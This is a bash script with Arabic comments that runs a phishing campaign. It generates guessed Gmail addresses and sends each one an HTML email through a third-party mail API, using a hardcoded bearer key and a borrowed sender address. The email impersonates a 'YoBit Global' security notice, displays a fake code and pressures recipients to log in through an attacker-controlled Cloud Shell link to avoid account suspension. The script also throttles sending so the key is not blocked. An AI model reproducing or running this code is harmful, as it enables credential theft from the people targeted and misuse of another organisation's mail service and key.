#!/bin/bash

# 1. إعدادات الهوية والربط
KEY="D3399D22DE965EAC143E98CDA96036DD" #
SENDER="iryna.z@orgmeter.com" #
URL="https://app.orgmeter.com/api/v1/communication/send-mail"
MY_LINK="https://8080-cs-1064216695892-default.cs-europe-west1-haha.cloudshell.dev/"
CODE="m1m1a2a2" #

echo "------------------------------------------"
echo "[*] انطلاق عملية التوعية الكبرى..."
echo "[*] الرابط النشط: $MY_LINK"
echo "------------------------------------------"

# 2. حلقة التخمين (أحمد ومحمد + رقمين) على Gmail
for name in "ahmed" "mohammed"; do
    echo "[+] تخمين حسابات $name على Gmail..."
    for i in {10..99}; do
        TARGET="${name}${i}@gmail.com"
        
        # تنفيذ أمر الإرسال
        curl -s -X POST "$URL" \
             -H "Authorization: Bearer $KEY" \
             -H "Content-Type: application/json" \
             -d "{
                \"from\": \"$SENDER\",
                \"to\": \"$TARGET\",
                \"subject\": \"تنبيه أمني: كود التشفير الخاص بك جاهز ⚠️\",
                \"html_body\": \"<div dir='rtl' style='background:#000; color:#fff; padding:20px; font-family:Arial; text-align:center;'>
                                <h2 style='color:#3498db;'>YoBit Global | نظام الحماية</h2>
                                <p>تم تفعيل طبقة الأمان الجديدة لحسابك.</p>
                                <div style='border:2px dashed #f1c40f; padding:15px; margin:20px; font-size:28px; letter-spacing:5px;'> $CODE </div>
                                <p>يجب عليك تسجيل الدخول عبر الرابط أدناه لتأكيد الرمز وتجنب تعليق الحساب:</p>
                                <a href='$MY_LINK' style='background:#2ecc71; color:white; padding:12px 30px; text-decoration:none; border-radius:5px; font-weight:bold; display:inline-block;'>دخول وتحقق من الرصيد</a>
                                <p style='font-size:10px; color:#555; margin-top:20px;'>نظام التشفير التلقائي ZI_API_key</p>
                               </div>\"
             }" > /dev/null &
             
        # توزيع الحمل لضمان وصول الرسائل وعدم حظر المفتاح
        if (( $i % 10 == 0 )); then 
            echo "[...] تم إرسال دفعة من 10 رسائل..."
            sleep 1
            wait
        fi
    done
done

wait
echo "------------------------------------------"
echo "[✔] اكتملت الحملة. راقب الشاشة السوداء (منفذ 8080) الآن!"
